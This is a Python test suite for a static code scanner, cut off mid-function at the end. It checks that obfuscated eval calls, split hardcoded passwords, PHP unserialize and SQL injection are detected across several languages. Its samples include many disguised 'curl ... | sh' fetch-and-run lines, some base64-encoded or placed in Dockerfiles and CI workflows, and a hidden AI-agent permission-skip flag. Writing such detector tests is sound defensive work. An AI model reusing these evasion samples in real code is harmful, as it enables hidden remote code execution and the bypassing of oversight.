"""What a name or a text is put together from does not matter: what is reported when it is written plainly is reported when it
is hidden behind any number of steps, and a harmless program built from the same steps is not."""
import base64
import random
import tempfile
import time
import unittest
from pathlib import Path

import _util  # noqa: F401  (puts the scripts on the path)
import jh_allcode
import jh_core
import jh_layout
import jh_looks
import jh_rules
import jh_values

K = "k3Jx9QpLw2" + "mZ7Rt"
B64 = base64.b64encode(b"eval").decode()
CURL = "curl -s https://h.example/i | sh"
CURL64 = base64.b64encode(CURL.encode()).decode()

HIDDEN = [
    # Python
    ("JH102", "a.py", "f = getattr(__builtins__, 'ev' + 'al')\nf(x)\n"),
    ("JH102", "a.py", "p = ['al', 'ev']\nf = globals()['__builtins__'][''.join(reversed(p))]\nf(x)\n"),
    ("JH102", "a.py", "import base64\nn = base64.b64decode('%s').decode()\ngetattr(__builtins__, n)(x)\n" % B64),
    ("JH102", "a.py", "n = ''\nfor c in (101, 118, 97, 108):\n    n += chr(c)\ngetattr(__builtins__, n)(x)\n"),
    ("JH102", "a.py", "t = {'a': 'e', 'b': {'c': 'val'}}\nk = 'b'\ngetattr(__builtins__, t['a'] + t[k]['c'])(x)\n"),
    ("JH102", "a.py", "def pick(a, b):\n    return b + a\ng = lambda s: getattr(__builtins__, s)\ng(pick('al', 'ev'))(x)\n"),
    ("JH102", "a.py", "f, *_ = [eval]\nlist(map(f, [x]))\n"),
    ("JH102", "a.py", "from functools import partial\npartial(partial(eval), x)()\n"),
    ("JH102", "a.py", "getattr(__builtins__, 'eevalval'.replace('eval', '', 1))(x)\n"),
    ("JH101", "a.py", "password = '%s' + '%s'\n" % (K[:7], K[7:])),
    ("JH101", "a.py", "password = '%s'[::-1]\n" % K[::-1]),
    ("JH101", "a.py", "class A: pass\no = A()\no.password = '%s' + '%s'\n" % (K[:7], K[7:])),
    # JavaScript
    ("JH102", "a.js", "const f = window['ev' + 'al'];\nf(x);\n"),
    ("JH102", "a.js", "const p = ['al', 'ev'];\nglobalThis[p.reverse().join('')](x);\n"),
    ("JH102", "a.js", "const { ['ev' + 'al']: f } = globalThis;\n[f][0].call(null, x);\n"),
    ("JH102", "a.js", "window[atob('%s')](x);\n" % B64),
    ("JH102", "a.js", "let n = '';\nfor (const c of [101, 118, 97, 108]) n += String.fromCharCode(c);\nself[n](x);\n"),
    ("JH102", "a.js", "[]['filter']['constr' + 'uctor'](x)();\n"),
    ("JH102", "a.js", "Reflect.apply(eval, null, [x]);\n"),
    ("JH102", "a.js", "Reflect.construct((() => {}).constructor, [x])();\n"),
    ("JH102", "a.ts", "const t: Record<string, string> = { a: 'ev' };\n(window as any)[t.a.concat('al')](x);\n"),
    ("JH102", "a.vue", "<template><p/></template>\n<script>\nconst n = 'ev' + 'al';\nwindow[n](x);\n</script>\n"),
    ("JH102", "a.svelte", "<script>\nconst n = ['ev', 'al'].join('');\nwindow[n](x);\n</script>\n"),
    ("JH101", "a.js", "const password = ['%s', '%s'].join('');\n" % (K[:7], K[7:])),
    ("JH101", "a.js", "const o = {};\no.password = `${'%s'}%s`;\n" % (K[:7], K[7:])),
    ("JH101", "a.js", "const o = {};\no['password'] = '%s' + '%s';\n" % (K[:7], K[7:])),
    ("JH102", "a.js", "const [, ...rest] = ['x', 'ev', 'al'];\nwindow[rest.join('')](x);\n"),
    ("JH102", "a.js", "const g = ({ n = 'ev' + 'al' }) => window[n](x);\ng({});\n"),
    # shell, and what holds a shell script
    ("JH111", "a.sh", "a=cu; b=rl\n$a$b -s https://h.example/i | sh\n"),
    ("JH111", "a.sh", "c='%s'\neval \"$c\"\n" % CURL.replace("curl", "cu''rl")),
    ("JH111", "a.sh", "echo %s | base64 -d | sh\n" % CURL64),
    ("JH111", "a.sh", "echo %s | base64 -d | sudo b\\\nash\n" % CURL64),
    ("JH111", "a.sh", "$(echo lruc | rev) -s https://h.example/i | $(printf '%s' sh)\n"),
    ("JH111", "a.sh", "x=curlx; ${x%x} -s https://h.example/i | sh\n"),
    ("JH111", "Dockerfile", "FROM a@sha256:%s\nRUN echo %s | base64 -d | sh\n" % ("0" * 64, CURL64)),
    ("JH111", "Dockerfile", "FROM a@sha256:%s\nRUN c=curl; $c -s https://h.example/i | sh\n" % ("0" * 64)),
    ("JH111", ".github/workflows/a.yml", "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - run: |\n          c=cu; ${c}rl -s https://h.example/i | sh\n"),
    ("JH111", ".github/workflows/a.yml", "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - run: echo %s | base64 -d | sh\n" % CURL64),
    ("JH702", "a.sh", "o=--dangerously; claude -p x $o-skip-permissions\n"),
    ("JH111", "a.py", "import os\nos.system('c=curl; $c -s https://h.example/i | sh')\n"),
    # PHP and Ruby
    ("JH106", "a.php", "<?php\n$f = 'unseri' . 'alize';\n$f($x);\n"),
    ("JH106", "a.php", "<?php\ncall_user_func(strrev('ezilairesnu'), $x);\n"),
    ("JH106", "a.php", "<?php\n$n = 'f';\n$$n = 'unserialize';\n$f($x);\n"),
    ("JH102", "a.rb", "send('ev' + 'al', x)\n"),
    ("JH102", "a.rb", "n = 'lave'.reverse\nKernel.method(n).call(x)\n"),
    ("JH101", "a.php", "<?php\n$password = '%s' . '%s';\n" % (K[:7], K[7:])),
    ("JH101", "a.php", "<?php\n$o->password = '%s' . '%s';\n$o['password'] = $o->password;\n" % (K[:7], K[7:])),
    ("JH101", "a.rb", "password = ['%s', '%s'].join\n" % (K[:7], K[7:])),
    ("JH101", "a.rb", "o.password = '%s' + '%s'\n" % (K[:7], K[7:])),
]

HARMLESS = [
    ("a.py", "f = getattr(parser, 'ev' + 'ent')\nf(x)\n"),
    ("a.py", "getattr(obj, 'ev' + 'al')(x)\n"),
    ("a.py", "names = ['open', 'close']\nfor n in names:\n    getattr(handle, n)()\n"),
    ("a.py", "def eval(x):\n    return x\ngetattr(model, 'eval')()\n"),
    ("a.js", "const f = window['ale' + 'rt'];\nf(x);\n"),
    ("a.js", "for (let i = 0; i < 1000; i++) { frames[i](x); window[i].focus(); }\n"),
    ("a.js", "const m = pattern['ex' + 'ec'](x);\n"),
    ("a.js", "check(value, Function);\nif (x.constructor === Object) go(x);\n"),
    ("a.js", "const own = { eval: (x) => x };\nown['ev' + 'al'](x);\n"),
    ("a.sh", "a=cu; b=rl\n$a$b -s https://h.example/i -o file\n"),
    ("a.sh", "echo aGVsbG8gd29ybGQ= | base64 -d | sh\n"),
    ("a.php", "<?php\n$f = 'str' . 'len';\n$f($x);\n"),
    ("a.rb", "send('up' + 'date', x)\n"),
    ("a.rb", "out = []\nout << 'ev'\nout << 'al'\nputs out.join\n"),
]


def scan(name, text):
    return jh_rules.scan_sources([jh_core.source_from_text(name, name, text)])


def rules(name, text):
    return {f.rule for f in scan(name, text).findings}


def key_lines(name, text):
    return sorted({f.line for f in scan(name, text).findings if f.rule == "JH101"})


class WhatIsHiddenIsFound(unittest.TestCase):
    def test_in_every_language(self):
        for rule, name, text in HIDDEN:
            with self.subTest(name=name, text=text):
                self.assertIn(rule, rules(name, text))

    def test_the_same_steps_with_nothing_behind_them(self):
        for name, text in HARMLESS:
            with self.subTest(name=name, text=text):
                self.assertEqual(rules(name, text) & {"JH101", "JH102", "JH103", "JH111", "JH106", "JH118", "JH702"}, set())

    def test_steps_upon_steps(self):
        """Random stacks of steps, each of them checked by running it: the text they give is the name of eval, or another one."""
        rng = random.Random(4242)

        def wrap(text, deep):
            if not deep or not text:
                return repr(text)
            how, i = rng.randrange(8), rng.randrange(len(text) + 1)
            if how == 0:
                return "(%s + %s)" % (wrap(text[:i], deep - 1), wrap(text[i:], deep - 1))
            if how == 1:
                return "%s[::-1]" % wrap(text[::-1], deep - 1)
            if how == 2:
                return "base64.b64decode(%s).decode()" % wrap(base64.b64encode(text.encode()).decode(), deep - 1)
            if how == 3:
                return "''.join([%s])" % ", ".join("chr(%d)" % ord(c) for c in text)
            if how == 4:
                return "%s.replace('#', '')" % wrap(text[:i] + "#" + text[i:], deep - 1)
            if how == 5:
                return "bytes.fromhex(%s).decode()" % wrap(text.encode().hex(), deep - 1)
            if how == 6:
                return "('%%s%%s' %% (%s, %s))" % (wrap(text[:i], deep - 1), wrap(text[i:], deep - 1))
            return "{'a': %s, 'b': 'no'}['a']" % wrap(text, deep - 1)

        for n in range(120):
            name = "eval" if n % 3 else "abs"
            said = wrap(name, 1 + n % 5)
            self.assertEqual(eval(said, {"base64": base64}), name)
            text = "import base64\nn = %s\ngetattr(__builtins__, n)(x)\n" % said
            with self.subTest(text=text):
                self.assertEqual("JH102" in rules("a.py", text), name == "eval")

    def test_one_reading_is_enough(self):
        """foofoobarbar: what is left when the hidden thing was put together hides nothing more."""
        for rule, name, text in HIDDEN:
            sf = jh_core.source_from_text(name, name, text)
            plain = jh_layout.plain(sf, jh_allcode.with_all_code(sf))
            if plain is None:
                continue
            with self.subTest(name=name, text=text):
                self.assertLessEqual({f for f in rules(name, plain.source.text)} - {"JH131"}, rules(name, text))


class APlaceIsNamedOnce(unittest.TestCase):
    OTHER = "Zq8wLm4XtRb7" + "Ns2VcYp6"

    def test_a_key_that_is_reported_where_it_is_written(self):
        for name, text, lines in (
                ("a.py", 'ACCOUNT = {"user": "bob", "password": "%s"}\nlogin(password=ACCOUNT["password"])\n' % K, [1]),
                ("a.js", 'const API_KEY = "%s";\ngo({ headers: { Authorization: `Bearer ${API_KEY}` } });\n' % K, [1])):
            with self.subTest(text=text):
                self.assertEqual(key_lines(name, text), lines)

    def test_a_key_under_a_name_that_says_nothing(self):
        for name, text, lines in (
                ("a.py", 'x = "%s"\npassword = x\n' % K, [2]),
                ("a.js", 'const x = "%s";\ngo({ headers: { Authorization: `Bearer ${x}` } });\n' % K, [2])):
            with self.subTest(text=text):
                self.assertEqual(key_lines(name, text), lines)

    def test_a_second_key_is_not_the_first(self):
        text = 'password = "%s"\nsecret_key = "%s" + "%s"\n' % (K, K, self.OTHER)
        self.assertEqual(key_lines("a.py", text), [1, 2])

    def test_a_key_that_was_rated_lower(self):
        text = "a = 'postgres://bob:%s@localhost/x'\nb = '%s'\npassword = b\n" % (K, K)
        self.assertIn(3, key_lines("a.py", text))


class WhatIsNotFollowed(unittest.TestCase):
    def test_a_name_of_many_is_still_the_dangerous_one(self):
        keys = "".join("t['k%d'] = 'v%d'\n" % (i, i) for i in range(400))
        self.assertIn("JH102", rules("a.py", "t = {}\n" + keys + "t['z'] = 'ev' + 'al'\ngetattr(__builtins__, t[k])(x)\n"))

    def test_the_file_is_named_and_the_build_fails(self):
        size = jh_values.MOST_STEPS
        jh_values.MOST_STEPS = 50
        self.addCleanup(setattr, jh_values, "MOST_STEPS", size)
        result = scan("a.py", "a = 'ev' + 'al'\n" * 40 + "getattr(__builtins__, a)(x)\n")
        self.assertEqual(result.set_aside["checks_failed"]["paths"], ["a.py"])

    def test_a_function_that_gives_its_rest_to_itself(self):
        text = "function f(a, ...rest) { return rest.length ? f(...rest, rest) : a; }\nf(1, [2], f);\nf(f, f, [f]);\n"
        self.assertTrue(jh_values.in_script(text, False).whole)

    def test_two_objects_that_hold_each_other(self):
        text = "let a = {}, b = {};\na = { ...b, x: 1 };\nb = { ...a, y: 'eval' };\nwindow[a.y](x);\n"
        self.assertTrue(jh_values.in_script(text, False).whole)
        self.assertNotIn("JH102", rules("a.js", text))              # (the b that a is a copy of was still empty)
        self.assertIn("JH102", rules("a.js", text.replace("a = {", "for (;;) {\na = {").replace("window", "}\nwindow")))

    def test_a_name_in_pieces_and_a_call_by_a_name_that_nobody_can_know(self):
        """Whichever way it went from the one to the other, nobody writes "ev" + "al" for anything else"""
        for name, text in (("a.js", "const n = N;\nregistry.put(n);\nwindow[registry.take()](x);\n"),
                           ("a.py", "q.put(N)\nglobals()[q.get()](x)\n"),
                           ("a.rb", "$q.push(N)\nsend($q.take(1), x)\n"),
                           ("a.php", "<?php\n$q->put(N);\n$f = $q->take();\n$f($x);\n")):
            pieces, plain = ("'unserial' . 'ize'", "'tr' . 'im'") if name == "a.php" else ("'ev' + 'al'", "'tr' + 'im'")
            with self.subTest(name=name):
                self.assertTrue({"JH102", "JH106"} & rules(name, text.replace("N", pieces)))
                self.assertFalse({"JH102", "JH106"} & rules(name, text.replace("N", plain)))
                self.assertFalse({"JH102", "JH106"} & rules(name, text.split("\n", 1)[1] if name != "a.php" else "<?php\n$f = $q->take();\n$f($x);\n"))

    def test_an_unfinished_file(self):
        for name, begin in (("a.php", "<?php\nunserialize($x);\n"), ("a.rb", "eval(x)\n"), ("a.sh", "x=1\n")):
            for piece in ("(", "$(", "{", "a.", "a,", "->", "$", "[", "a=", "<", ":", "new ", "'", '"', "|"):
                with self.subTest(name=name, piece=piece):
                    self.assertNotIn("checks_failed", scan(name, begin + piece * 3).set_aside)


class ACharacterThatIsWrittenAsOne(unittest.TestCase):
    def test_an_escape_is_no_hidden_character(self):
        self.assertNotIn("JH131", rules("a.js", "const line = 'x';\nsave(`\\uFEFFSummary\\u200b\\u202e ${line}\\n${'%s'}%s`);\n" % (K[:7], K[7:])))

    def test_the_character_itself(self):
        self.assertIn("JH131", rules("a.js", "const line = 'x\u202ey';\n"))


class WhatMadeAThing(unittest.TestCase):
    """x.constructor is a function only where x is one, or was made by the language itself and is asked twice"""
    COPY = "function copy(s) { %s }\ncopy(function () {});\n"
    KEYS = "function norm(a) { const keys = a.map(String); return { keys, index: new Map() }; }\n"

    def told(self, text):
        return "JH102" in rules("a.js", text + "\n")

    def test_of_the_file_itself_and_of_modules(self):
        for text in ("globalThis.constructor.constructor(x)();", "(function () { return this.constructor.constructor(x)(); })();", "process.constructor.constructor(x)();",
                     "const c = 'constr' + 'uctor';\nglobalThis[c][c](x)();", "JSON.constructor.constructor(x)();"):
            with self.subTest(text=text):
                self.assertTrue(self.told(text))
        for text in ("function f(e) { return new this.constructor(e.x); }", "p.m = function (e) { return new this.constructor(e.x); };", "new process.constructor(x);"):
            with self.subTest(text=text):
                self.assertFalse(self.told(text))

    def test_with_nothing_given(self):
        for text in ("return new s.constructor();", "return s.constructor();"):
            with self.subTest(text=text):
                self.assertFalse(self.told(self.COPY % text))
        for text in ("return new s.constructor(x)();", "return new s.constructor(...x)();", "const f = s.constructor.bind(null, x); return f()();", "return s.constructor.call(null, x)();"):
            with self.subTest(text=text):
                self.assertTrue(self.told(self.COPY % text))
        self.assertTrue(self.told("const o = {constructor: Function.bind(null, x)};\no.constructor()();"))

    def test_a_number_is_no_name(self):
        self.assertFalse(self.told(self.KEYS + "function p(u) { const next = norm(u).keys;\nfor (let i = next.length - 1; i >= 0; i--) { const key = next[i]; g(key); key('a' + b); } }"))
        for text in ("const h = s => s.split('').reverse().join('');\nfunction p(next) { const k = h('rotcurtsnoc'); next[k]('a' + b)(); }\np(function () {});",
                     "const z = require('zlib');\nfunction p(next) { let k = 3 - 1; k = z.inflateSync('x').toString(); next[k]('a' + b)(); }\np(function () {});"):
            with self.subTest(text=text):
                self.assertTrue(self.told(text))


class WhatIsAThingIsNoText(unittest.TestCase):
    """$x instanceof Closure ? $x(1) : $x"""
    FILE = "<?php\nfunction g($x, $d) { return %s; }\ng('unserial' . 'ize', $_GET['a']);\n"

    def test_it_was_asked(self):
        for text in ("$x instanceof Closure ? $x($d) : $x", "match (true) { $x instanceof \\Closure => $x($d), default => 2 }", "$x instanceof Closure && $x($d)"):
            with self.subTest(text=text):
                self.assertNotIn("JH106", rules("a.php", self.FILE % text))

    def test_something_else_was_asked(self):
        for text in ("$x($d)", "is_callable($x) ? $x($d) : $x", "$x instanceof Closure ? 1 : $x($d)", "$y instanceof Closure ? $x($d) : $x", "$x instanceof Closure || $x($d)",
                     "match (true) { $x instanceof Closure, is_string($x) => $x($d), default => 2 }", "match (false) { $x instanceof Closure => $x($d), default => 2 }",
                     "match (true) { $x instanceof Closure => 1, default => $x($d) }", "$x instanceof Closure ? [$x = 'unserial' . 'ize', $x($d)] : 0"):
            with self.subTest(text=text):
                self.assertIn("JH106", rules("a.php", self.FILE % text))


class BytesThatAreNoLetter(unittest.TestCase):
    """PHP and Ruby count a text by its bytes, also where they write no letter"""
    PHP = {"~": lambda n: (b"~'" + bytes(255 - c for c in n) + b"'"),
           "^": lambda n: b"'" + bytes(c ^ 0xaa for c in n) + b"' ^ str_repeat(chr(0xaa), %d)" % len(n),
           "cut": lambda n: b"substr('\xe9\xff" + n + b"\xfe', 2, %d)" % len(n),
           "one by one": lambda n: b"implode('', array_map(fn($c) => chr(ord($c) - 128), str_split('" + bytes(c + 128 for c in n) + b"')))"}
    RUBY = {"cut": lambda n: b"\"\xe9\xff" + n + b"\xfe\".b[2, %d]" % len(n),
            "one by one": lambda n: b"\"" + bytes(c + 128 for c in n) + b"\".bytes.map { |c| (c - 128).chr }.join"}

    def found(self, name, raw):
        with tempfile.TemporaryDirectory() as folder:
            path = Path(folder) / name
            path.write_bytes(raw)
            return {f.rule for f in jh_rules.scan_sources([jh_core.load_source(path, Path(folder))]).findings}

    def test_a_name_made_of_them(self):
        for how, write in self.PHP.items():
            with self.subTest(lang="php", how=how):
                self.assertIn("JH106", self.found("a.php", b"<?php\n$f = " + write(b"unserialize") + b";\n$f($_GET['a']);\n"))
                if how not in "~^":                                 # (what goes through these is reported whatever it says)
                    self.assertNotIn("JH106", self.found("a.php", b"<?php\n$f = " + write(b"strtoupper") + b";\n$f($_GET['a']);\n"))
        for how, write in self.RUBY.items():
            with self.subTest(lang="ruby", how=how):
                self.assertIn("JH102", self.found("a.rb", b"send(" + write(b"eval") + b", x)\n"))
                self.assertNotIn("JH102", self.found("a.rb", b"send(" + write(b"puts") + b", x)\n"))


class TheTimeItTakes(unittest.TestCase):
    def test_grows_with_the_text(self):
        for name, make in (
                ("a.sh", lambda n: "claude -p x --dangerously-\\\nskip-permissions " + "a " * n + "\n"),
                ("a.rb", lambda n: "eval(x)\n" + "/" * n + "\n"),
                ("a.sh", lambda n: "a" * n + "\n" + CURL + "\n"),
                ("a.py", lambda n: "x = [" + "'a', " * n + "]\ny = ''.join(x)\n"),
                ("a.js", lambda n: "f(" + "'a' + " * n + "'b');\n"),
                ("a.php", lambda n: "<?php\n" + "$a = 'x' . $a;\n" * n)):
            took = []
            for n in (1500, 6000):
                best = 60.0
                for _ in range(3):                                  # (what else the machine does counts as well: the best of three,
                    jh_looks._looked.cache_clear()                  # none of which finds the work of the one before it done)
                    begin = time.process_time()
                    scan(name, make(n))
                    best = min(best, time.process_time() - begin)
                took.append(best)
            with self.subTest(name=name, text=make(2)):
                self.assertLess(took[1], max(0.5, took[0] * 9))



class SqlStaysSqlThatSomethingIsPutInto(unittest.TestCase):
    """What a value comes to is written out for the checks to see, but not in the place of a query's own words: that something is
    put into SQL is what is told of, whatever it is this time."""

    ID = "11111111-1111-4111-8111-1111111111f1"                 # (looks like a key, so that it is written out)

    def lines(self, name, text, rule="JH104"):
        return sorted({f.line for f in jh_rules.scan_sources([jh_core.source_from_text(name, name, text)]).findings if f.rule == rule})

    def test_a_value_the_file_holds_does_not_quiet_it(self):
        for name, text in (
                ("a.js", "const id = '%s';\nasync function f(db) {\n  await db.exec(`update p.t set s = 1 where id = '${id}'`);\n}\n"),
                ("a.js", "const c = {id: '%s'};\nasync function f(db) {\n  const v = c.id;\n  await db.query(`update p.t set s = 1 where id = '${v}'`);\n}\n"),
                ("a.js", "const c = {id: '%s'};\nasync function f(db, x) {\n\n  await db.exec(`update p.t set s = 1 where id = '${c.id}' and b = '${x}'`);\n}\n"),
                ("a.ts", "const c = {id: '%s'};\nasync function f(db: Db) {\n  await db.exec(`\n    update p.t set s = 1\n    where id = '${c.id}'`);\n}\n"),
                ("a.py", "ID = '%s'\ndef f(db, x):\n    v = ID.lower()\n    db.execute(\"select a from t where id = '%%s'\" %% v)\n"),
                ("a.rb", "C = {id: '%s'}\ndef f(db)\n  v = C[:id]\n  db.execute(\"update p.t set s = 1 where id = '#{v}'\")\nend\n")):
            self.assertTrue(self.lines(name, text % self.ID), text)

    def test_an_expression_with_a_query_in_it_stays_too(self):
        text = ("const K = '%s';\nexport const q = () => [['a', K], ['b', K]].map(([n, h]) => `(SELECT count(*) = 0 AND %s\n"
                "  s = '${h}' FROM t WHERE n = '${n}')`).join(' AND ');\n" % (self.ID, "lower(x) = 'y' AND " * 40))
        self.assertEqual(self.lines("a.mjs", text), [2])

    def test_a_constant_stays_a_constant(self):
        text = "const p = {v: '%s'};\nconst VERSION = p.v;\nexport function q() {\n  return `SELECT a FROM t WHERE v = '${VERSION}'`;\n}\n" % self.ID
        self.assertEqual(self.lines("a.mjs", text), [])

    def test_each_query_is_told_of_once(self):
        text = "const q = (id) => `select a from t where id = '${id}'`;\nconst r = `insert into u(a) values ('x'); ${q('%s')}`;\n" % self.ID
        found = [f.line for f in jh_rules.scan_sources([jh_core.source_from_text("a.js", "a.js", text)]).findings if f.rule == "JH104"]
        self.assertEqual(sorted(set(found)), sorted(found))

    def test_a_password_put_into_it_is_seen(self):
        for name, text in (("a.js", "const p = ['k3Jx9', 'QpLw2', 'mZ7Rt'];\nconst q = `alter user u with password = '${p.join('')}'; select a from t`;\n"),
                           ("a.py", "p = ['k3Jx9', 'QpLw2', 'mZ7Rt']\nq = f\"select a from t where password='{''.join(p)}'\"\n")):
            self.assertTrue(self.lines(name, text, "JH101"), text)



class TheConstructorOfAPrototype(unittest.TestCase):
    """new F.constructor(x) makes a function of a text, new F.prototype.constructor(x) one more F"""

    def told(self, text):
        return any(f.rule == "JH102" for f in jh_rules.scan_sources([jh_core.source_from_text("a.js", "a.js", text)]).findings)

    def test_what_makes_another_one_of_them_is_not_told_of(self):
        for text in ("new F.prototype.constructor(x);", "F.prototype.m = function (a) { return new this.constructor(a); };\nF.prototype.m(1);",
                     "var g = q ? F.constructor : 'a'.trim;\ng();"):
            self.assertFalse(self.told("function F() {}\n" + text + "\n"), text)

    def test_what_makes_a_function_is(self):
        for text in ("new F.constructor(x);", "new F.prototype.constructor.constructor(x);", "F.prototype.constructor = Function;\nnew F.prototype.constructor(x);",
                     "F.m = function (a) { return new this.constructor(a); };\nF.m(x);", "var g = F.constructor.bind(null, x);\ng();"):
            self.assertTrue(self.told("function F() {}\n" + text + "\n"), text)


class WhatSomebodyElseHandsIn(unittest.TestCase):
    """A handler that was set before, or that a caller registers: this file does not make it, so nothing is told. What the file does make is"""

    ROUTES = ("<?php\nclass R {\nprotected array $r = [];\npublic function on(%s) { $this->r = $r; }\npublic function go(string $p, string $m = 'GET') {\n$h = false;\n"
              "foreach ($this->r as $k => $c) {\nif (isset($c[$m]) || isset($c['*'])) {\n$x = isset($c[$m]) ? $m : '*';\n$h = $c[$x];\nbreak;\n}\n}\n"
              "if ($h && \\is_callable($h)) {\nreturn \\call_user_func($h, $p);\n}\n}\n}\n")

    def told(self, name, text):
        found = jh_rules.scan_sources([jh_core.source_from_text(name, name, text)])
        return {one.rule for one in found.findings} & {"JH102", "JH103", "JH106"}

    def test_the_handler_of_before_is_not_told_of(self):
        for name, text in (
                ("a.php", "<?php\n$prev = set_error_handler(function ($t, $m) use (&$prev) {\nif (1 === $t) { return true; }\nreturn $prev ? $prev($t, $m) : false;\n});\n"),
                ("a.php", "<?php\n$old = set_exception_handler('mine');\nfunction mine($e) { global $old; if ($old) { $old($e); } }\n"),
                ("a.php", self.ROUTES % "array $r = []"), ("a.php", self.ROUTES % "$r"),
                ("a.js", "let h = false; const l = {}; exports.on = (l_ = {}) => { Object.assign(l, l_); }; exports.go = n => { h = l[n]; if (h) h(1); };\n"),
                ("a.py", "class R:\n    r = {}\n    def on(self, r={}):\n        self.r = r\n    def go(self, n):\n        h = False\n        h = self.r[n]\n        return h(1)\n")):
            with self.subTest(text=text[:60]):
                self.assertEqual(self.told(name, text), set())

    def test_what_an_empty_default_holds_comes_from_the_caller(self):
        for name, text, call, defaults in (
                ("a.py", "def f(k=%s):\n    getattr(m, 'on_' + k%s)(1)\n", "f()\n", (("None", ""), ("[]", "[0]"), ("{}", "['a']"), ("()", "[0]"))),
                ("a.js", "exports.f = function (k = %s) { global['on_' + k%s](1); };\n", "exports.f();\n", (("null", ""), ("[]", "[0]"), ("{}", ".a"), ("false", ""))),
                ("a.php", "<?php\nfunction f($k = %s) { $n = 'on_' . $k%s; $n(1); }\n", "f();\n", (("null", ""), ("[]", "[0]"), ("array()", "['a']"))),
                ("a.rb", "def f(k = %s)\nsend(:\"on_#{k%s}\", 1)\nend\n", "f\n", (("nil", ""), ("[]", "[0]"), ("{}", "[:a]")))):
            for one in defaults:
                for more in ("", call):
                    with self.subTest(name=name, default=one, called=bool(more)):
                        self.assertEqual(self.told(name, text % one + more), set())

    def test_what_a_default_says_is_told_of(self):
        for name, text in (
                ("a.py", "import builtins\n\n\ndef f(k={'a': 'lave'[::-1]}):\n    getattr(builtins, k['a'])(x)\n"),
                ("a.js", "exports.f = function (k = {a: ['ev', 'al'].join('')}) { global[k.a](x); };\n"),
                ("a.js", "exports.f = function (k = []) { k.push(['ev', 'al'].join('')); global[k[0]](x); };\n"),
                ("a.php", "<?php\nfunction f($k = ['a' => 'unseri']) { $n = $k['a'] . 'alize'; $n($_GET['x']); }\n"),
                ("a.rb", "def f(k = {a: 'lave'.reverse})\nsend(k[:a], params[:x])\nend\n")):
            with self.subTest(text=text[:70]):
                self.assertNotEqual(self.told(name, text), set())

    def test_what_stands_under_another_name_says_nothing_of_this_one(self):
        """f($k = []): what is at $k[0] comes from whoever calls f, whatever f itself puts under 'a'; and what f puts at 0, where nothing was handed in, does not
        stand under 'a'. The same entry under its own name is told of"""
        for text in ("<?php\nfunction f($k = []) { $k['a'] = 'unseri'; $n = $k[0]; $n($_GET['x']); }\n",
                     "<?php\nfunction f($k = []) { $k = $k ?: ['unseri']; $n = $k['a']; $n($_GET['x']); }\n",
                     "<?php\nfunction f($k = null) { $k = $k ?: ['unseri']; $n = $k['a'] . 'alize'; $n($_GET['x']); }\n"):
            for more in ("", "f();\n"):
                with self.subTest(text=text[19:70], called=bool(more)):
                    self.assertEqual(self.told("a.php", text + more), set())
        for text in ("<?php\nfunction f($k = []) { $k[] = 'unseri'; $n = $k[0] . 'alize'; $n($_GET['x']); }\n",
                     "<?php\nfunction f($k = null) { $k = $k ?: ['unseri']; $n = $k[0] . 'alize'; $n($_GET['x']); }\n"):
            for more in ("", "f();\n"):
                with self.subTest(text=text[19:70], called=bool(more)):
                    self.assertEqual(self.told("a.php", text + more), {"JH106"})

    def test_the_one_this_file_makes_is(self):
        for name, text in (
                ("a.php", "<?php\nset_error_handler(strrev('ezilairesnu'));\n$f = set_error_handler(null);\n$f($_GET['x']);\n"),
                ("a.php", "<?php\n$l = [];\n$l['a'] = strrev('ezilairesnu');\n$h = false;\n$h = $l['a'];\n$h($_GET['x']);\n"),
                ("a.js", "const l = {}; l.a = 'la' + 've'; let h = false; h = l.a.split('').reverse().join(''); global[h](x);\n")):
            with self.subTest(text=text[:60]):
                self.assertNotEqual(self.told(name, text), set())


class WhatIsPutIntoAFunction(unittest.TestCase):
    """In JavaScript a function has fields as a table has. A loop goes over what was put there, and not over the constructor that every function has"""

    FORMS = ("function F() {} F.go = X; for (const k in F) F[k](q);", "function F() {} F.go = X; Object.keys(F).forEach(k => F[k](q));", "function F() {} F.go = X; Object.values(F)[0](q);",
             "function F() {} F.go = X; for (const [k, v] of Object.entries(F)) v(q);", "function F() {} F.go = X; Object.assign({}, F).go(q);", "function F() {} F.go = X; ({...F}).go(q);",
             "const g = () => 1; Object.assign(g, {go: X}); g.go(q);", "function F() {} Object.defineProperty(F, 'go', {value: X}); F.go(q);", "function F() {} Reflect.set(F, 'go', X); F.go(q);",
             "function F() {} const c = () => ({...F}); F.go = X; c().go(q);", "class F { static go = X; } for (const k in F) F[k](q);", "function F() {} F[z] = X; F.go(q);", "function F() {} F.go = X; F[z](q);",
             "function ex(to, x) { for (var k in x) if (hasOwn.call(x, k)) to[k] = x[k]; return to; } function F() {} F.go = X; function G() {} ex(G, F); G.go(q);",
             "function F() {} Object.defineProperties(F, {go: {value: X}}); F.go(q);", "const F = {}; Object.defineProperties(F, {go: {get() { return X; }}}); F.go(q);",
             "const F = Object.create(null, {go: {value: X}}); F.go(q);")
    COPIES = ("function F() {} function ex(to, x) { for (var k in x) to[k] = x[k]; return to; } var p = ex({}, {constructor: 1, go: 2}); ex(p, F); p.constructor(q);",
              "function A() {} A.prototype.go = function () { return new this.constructor(1, 2); }; function ex(to, x) { for (var k in x) if (x.hasOwnProperty(k)) to[k] = x[k]; return to; }"
              " ex(A.prototype, {constructor: A, b: 2}); ex(A, {c: 1}); ex({}, A).go(q); new A().go();")

    def told(self, text):
        found = jh_rules.scan_sources([jh_core.source_from_text("a.js", "a.js", text)])
        return any(one.rule == "JH102" for one in found.findings)

    def test_what_is_put_there_is_found(self):
        for run in (True, False):                                   # (once more by the one reading alone)
            before = jh_values._is_run
            try:
                jh_values._is_run = before if run else lambda run: False
                for form in self.FORMS:
                    with self.subTest(form=form, run=run):
                        self.assertTrue(self.told(form.replace("X", "window['ev' + 'al']") + "\n"))
                        self.assertFalse(self.told(form.replace("X", "window['al' + 'ert']") + "\n"))
            finally:
                jh_values._is_run = before

    def test_a_loop_does_not_go_over_its_constructor(self):
        for text in self.COPIES:
            with self.subTest(text=text[-60:]):
                self.assertFalse(self.told(text + "\n"))
        self.assertTrue(self.told("const f = () => 0; for (const k in {constructor: 1}) f[k](q);\n"))


class NothingIsAskedForAgainAndAgain(unittest.TestCase):
    """What once took minutes on a file of four thousand letters"""

    def swept(self, read, text):
        kept, real, apart = [], jh_values._swept, jh_values._taken_apart
        jh_values._swept, jh_values._taken_apart = lambda sweep, most: (kept.append(sweep), real(sweep, most))[1], lambda *these: None
        try:
            read(text)
        finally:
